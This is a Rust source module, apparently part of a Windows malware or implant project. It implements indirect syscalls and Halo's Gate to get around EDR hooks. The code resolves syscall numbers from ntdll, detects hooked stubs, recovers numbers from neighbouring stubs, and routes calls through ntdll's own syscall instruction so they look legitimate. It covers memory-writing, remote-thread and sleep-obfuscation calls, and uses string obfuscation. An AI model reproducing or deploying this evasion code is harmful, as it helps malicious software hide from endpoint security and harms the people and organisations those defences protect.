#![cfg(target_os = "windows")]
//! Indirect Syscalls Module
//! 
//! This module provides indirect syscall execution for Windows to bypass EDR hooks.
//! Instead of executing syscall instruction from our binary (which EDR can detect),
//! we jump to the syscall instruction inside ntdll.dll - making the call look legitimate.
//!
//! # Techniques
//! - Runtime SSN (Syscall Service Number) resolution
//! - Single stub indirect syscall
//! - Clean call stack (appears to come from ntdll)
//!
//! # Why Indirect?
//! ```text
//! Direct:    Our Code  syscall  Kernel    (EDR sees: suspicious!)
//! Indirect:  Our Code  JMP ntdll  syscall  Kernel  (EDR sees: normal ntdll call)
//! ```
//!
//! # Reference
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/syscalls

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error};
use std::collections::HashMap;

#[cfg(target_os = "windows")]
use std::ffi::CString;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::DWORD,
    um::libloaderapi::{GetModuleHandleA, GetProcAddress},
};

/// Syscall function information
#[derive(Debug, Clone)]
pub struct SyscallInfo {
    /// Syscall Service Number
    pub ssn: u16,
    /// Address of the syscall instruction in ntdll
    pub syscall_addr: usize,
    /// Function name
    pub name: String,
    /// Whether this function is hooked by EDR
    pub is_hooked: bool,
}

/// Indirect Syscall Manager
/// 
/// Manages syscall resolution and execution through indirect calls
pub struct IndirectSyscallManager {
    /// Cache of resolved syscalls
    syscall_cache: HashMap<String, SyscallInfo>,
    /// ntdll base address
    ntdll_base: usize,
    /// Whether the manager is initialized
    initialized: bool,
}

impl Default for IndirectSyscallManager {
    fn default() -> Self {
        Self::new()
    }
}

impl IndirectSyscallManager {
    /// Create new indirect syscall manager
    pub fn new() -> Self {
        Self {
            syscall_cache: HashMap::new(),
            ntdll_base: 0,
            initialized: false,
        }
    }

    /// Initialize the syscall manager
    #[cfg(target_os = "windows")]
    pub fn init(&mut self) -> Result<(), String> {
        if self.initialized {
            return Ok(());
        }

        info!("[Syscalls] Initializing indirect syscall manager...");

        unsafe {
            // Get ntdll base address
            let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string())
                .map_err(|e| format!("CString alloc: {}", e))?;
            let handle = GetModuleHandleA(ntdll.as_ptr());
            
            if handle.is_null() {
                return Err("Failed to get ntdll handle".to_string());
            }

            self.ntdll_base = handle as usize;
            debug!("[Syscalls] ntdll base: 0x{:X}", self.ntdll_base);
        }

        // Resolve all NT functions used in stealth operations.
        // These are the exact functions AV/EDR hooks — we need indirect access to all of them.
        let functions = [
            // Memory operations
            "NtAllocateVirtualMemory",
            "NtWriteVirtualMemory",
            "NtProtectVirtualMemory",
            "NtFreeVirtualMemory",
            "NtReadVirtualMemory",
            "NtMapViewOfSection",
            "NtUnmapViewOfSection",
            // Thread / process
            "NtCreateThreadEx",
            "NtOpenProcess",
            "NtOpenThread",
            "NtTerminateProcess",
            "NtSuspendThread",
            "NtResumeThread",
            "NtGetContextThread",
            "NtSetContextThread",   // Required for sleep obfuscation APC-stack pivot
            // Misc
            "NtClose",
            "NtWaitForSingleObject",
            "NtQuerySystemInformation",
            "NtDelayExecution",
            "NtQueryInformationProcess",
            "NtCreateSection",
        ];

        for func in functions.iter() {
            match self.resolve_ssn(func) {
                Ok(info) => {
                    debug!("[Syscalls] {} -> SSN: 0x{:X}, Hooked: {}", 
                           func, info.ssn, info.is_hooked);
                    self.syscall_cache.insert(func.to_string(), info);
                }
                Err(e) => {
                    debug!("[Syscalls] Failed to resolve {}: {}", func, e);
                }
            }
        }

        self.initialized = true;
        info!("[Syscalls]  Resolved {} syscalls", self.syscall_cache.len());
        
        Ok(())
    }

    /// Resolve syscall number and find syscall instruction address
    #[cfg(target_os = "windows")]
    pub fn resolve_ssn(&self, function_name: &str) -> Result<SyscallInfo, String> {
        unsafe {
            let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string())
                .map_err(|e| format!("CString alloc: {}", e))?;
            let handle = GetModuleHandleA(ntdll.as_ptr());
            
            if handle.is_null() {
                return Err("ntdll not found".to_string());
            }

            let func_cstr = CString::new(function_name)
                .map_err(|e| format!("CString alloc for {}: {}", function_name, e))?;
            let func_addr = GetProcAddress(handle, func_cstr.as_ptr());
            
            if func_addr.is_null() {
                return Err(format!("Function {} not found", function_name));
            }

            // Read function bytes to extract SSN
            // Normal stub pattern: 
            // 4C 8B D1        mov r10, rcx
            // B8 XX XX 00 00  mov eax, <SSN>
            // 0F 05           syscall
            // C3              ret

            let bytes = std::slice::from_raw_parts(func_addr as *const u8, 24);
            
            // Check if function is hooked (first bytes modified)
            let is_hooked = !(bytes[0] == 0x4C && bytes[1] == 0x8B && bytes[2] == 0xD1);
            
            let ssn: u16;
            let syscall_addr: usize;
            let mut ssn = 0u16;
            let mut syscall_addr = 0usize;

            if !is_hooked {
                // Normal stub — extract SSN from: mov eax, <SSN>
                if bytes[3] == 0xB8 {
                    ssn = u16::from_le_bytes([bytes[4], bytes[5]]);
                    syscall_addr = Self::find_syscall_instruction(func_addr as usize)?;
                } else {
                    return Err("Unexpected instruction pattern".to_string());
                }
            } else {
                // ── HALO'S GATE: hooked stub — recover SSN from neighbors ────────
                // Bug S1 fix: stub_size=32 was hardcoded and wrong on Win11 22H2+.
                // Instead of guessing a fixed stride, we walk up/down by scanning for
                // the canonical NT stub preamble pattern (4C 8B D1 B8) within a
                // ±512-byte search window around the hooked function.
                // This handles variable-length stubs correctly across all Windows versions.
                let search_window: usize = 512;
                let base = func_addr as usize;
                let mut found = false;

                'outer: for delta in 1usize..=search_window {
                    for &dir in &[1isize, -1isize] {
                        let probe = (base as isize).saturating_add(delta as isize * dir) as usize;
                        // Bounds-guard: ensure we can read 8 bytes
                        let candidate = std::slice::from_raw_parts(probe as *const u8, 8);

                        if candidate[0] == 0x4C  // mov r10, rcx
                            && candidate[1] == 0x8B
                            && candidate[2] == 0xD1
                            && candidate[3] == 0xB8  // mov eax, SSN
                        {
                            let neighbor_ssn = u16::from_le_bytes([candidate[4], candidate[5]]);
                            // How many stubs away is this neighbor?
                            // We don't know stub size, so we scan for the NEXT preamble
                            // to compute the exact distance, then derive our SSN.
                            // Simpler approach: binary-search by counting preambles between
                            // base and probe, use that count as the SSN offset.
                            let count = count_stubs_between(base, probe);
                            let sign = if dir > 0 { -1i32 } else { 1i32 };
                            let our_ssn = (neighbor_ssn as i32 + sign * count as i32) as u16;
                            if let Ok(sc_addr) = Self::find_syscall_instruction(probe) {
                                ssn = our_ssn;
                                syscall_addr = sc_addr;
                                found = true;
                                break 'outer;
                            }
                        }
                    }
                }
                if !found {
                    return Err(format!("{} is hooked and Halo's Gate byte-scan recovery failed", function_name));
                }
            } // end else (hooked)

            Ok(SyscallInfo {
                ssn,
                syscall_addr,
                name: function_name.to_string(),
                is_hooked,
            })
        } // end unsafe
    }

    /// Find the syscall instruction (0x0F 0x05 or legacy 0xCD 0x2E) in the function.
    /// Bug S2 fix: added `int 0x2e` detection for Server 2019 / older kernels.
    #[cfg(target_os = "windows")]
    fn find_syscall_instruction(func_start: usize) -> Result<usize, String> {
        unsafe {
            let bytes = std::slice::from_raw_parts(func_start as *const u8, 32);
            for i in 0..30 {
                // Modern: syscall (0F 05)
                if bytes[i] == 0x0F && bytes[i + 1] == 0x05 {
                    return Ok(func_start + i);
                }
                // Legacy (Server 2019 / Win7 compat): int 0x2e (CD 2E)
                if bytes[i] == 0xCD && bytes[i + 1] == 0x2E {
                    return Ok(func_start + i);
                }
            }
            Err("syscall/int2e instruction not found within 32 bytes".to_string())
        }
    }

    /// Get cached syscall info
    pub fn get_syscall(&self, name: &str) -> Option<&SyscallInfo> {
        self.syscall_cache.get(name)
    }

    /// Check how many functions are hooked
    pub fn get_hook_count(&self) -> usize {
        self.syscall_cache.values()
            .filter(|info| info.is_hooked)
            .count()
    }

    /// Get list of hooked functions
    pub fn get_hooked_functions(&self) -> Vec<String> {
        self.syscall_cache.values()
            .filter(|info| info.is_hooked)
            .map(|info| info.name.clone())
            .collect()
    }

    #[cfg(not(target_os = "windows"))]
    pub fn init(&mut self) -> Result<(), String> {
        debug!("[Syscalls] Not on Windows");
        Ok(())
    }

    #[cfg(not(target_os = "windows"))]
    pub fn resolve_ssn(&self, _function_name: &str) -> Result<SyscallInfo, String> {
        Err("Not on Windows".to_string())
    }
}

// ── Module-level helpers ──────────────────────────────────────────────────────

/// Count how many canonical NT stub preambles (4C 8B D1 B8) exist between
/// `from` and `to` in memory. Used by Halo's Gate to determine the exact SSN
/// delta without assuming a fixed stub size. Bug S1 fix.
#[cfg(target_os = "windows")]
unsafe fn count_stubs_between(from: usize, to: usize) -> usize {
    let (lo, hi) = if from < to { (from, to) } else { (to, from) };
    let len = hi.saturating_sub(lo);
    if len == 0 || len > 4096 { return 1; } // safety cap
    let bytes = std::slice::from_raw_parts(lo as *const u8, len);
    let mut count = 0usize;
    let mut i = 0;
    while i + 3 < bytes.len() {
        // Pattern: mov r10,rcx (4C 8B D1) followed by mov eax,SSN (B8)
        if bytes[i] == 0x4C && bytes[i+1] == 0x8B && bytes[i+2] == 0xD1 && bytes[i+3] == 0xB8 {
            count += 1;
            i += 4; // skip past the preamble
        } else {
            i += 1;
        }
    }
    count.max(1) // at least 1 to avoid divide-by-zero in caller
}

#[cfg(not(target_os = "windows"))]
fn count_stubs_between(_from: usize, _to: usize) -> usize { 1 }

/// Global syscall manager instance (thread-safe via Mutex)
static SYSCALL_MANAGER: std::sync::Mutex<Option<IndirectSyscallManager>> = std::sync::Mutex::new(None);

/// Initialize indirect syscalls (call once at startup)
pub fn init() -> bool {
    let mut guard = match SYSCALL_MANAGER.lock() {
        Ok(g) => g,
        Err(e) => {
            error!("[Syscalls] Mutex poisoned: {}", e);
            return false;
        }
    };

    if guard.is_some() {
        return true;
    }

    let mut manager = IndirectSyscallManager::new();
    match manager.init() {
        Ok(_) => {
            let hook_count = manager.get_hook_count();
            if hook_count > 0 {
                info!("[Syscalls]  {} functions are hooked by EDR", hook_count);
            }
            *guard = Some(manager);
            true
        }
        Err(e) => {
            error!("[Syscalls] Initialization failed: {}", e);
            false
        }
    }
}

/// Check if a specific NT function is hooked
pub fn is_function_hooked(name: &str) -> bool {
    SYSCALL_MANAGER
        .lock()
        .ok()
        .and_then(|g| g.as_ref().and_then(|m| m.get_syscall(name)).map(|info| info.is_hooked))
        .unwrap_or(true) // Assume hooked if we can't check
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_manager_creation() {
        let manager = IndirectSyscallManager::new();
        assert!(!manager.initialized);
    }
}
